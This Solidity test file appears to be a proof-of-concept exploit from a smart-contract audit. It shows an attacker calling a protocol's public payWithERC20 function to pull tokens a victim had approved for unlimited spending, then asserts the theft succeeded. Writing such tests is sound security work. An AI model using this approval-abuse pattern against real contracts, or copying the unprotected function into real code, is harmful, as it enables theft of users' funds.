// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_526_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Normal setup: victim holds tokens and approves the protocol to spend them.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker abuses the public payWithERC20 to pull victim's approved funds to himself.
        uint256 beforeBal = mockToken.balanceOf(attacker);
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);
        uint256 afterBal = mockToken.balanceOf(attacker);

        assertEq(afterBal - beforeBal, 100e18, "attacker did not steal victim funds");
    }
}
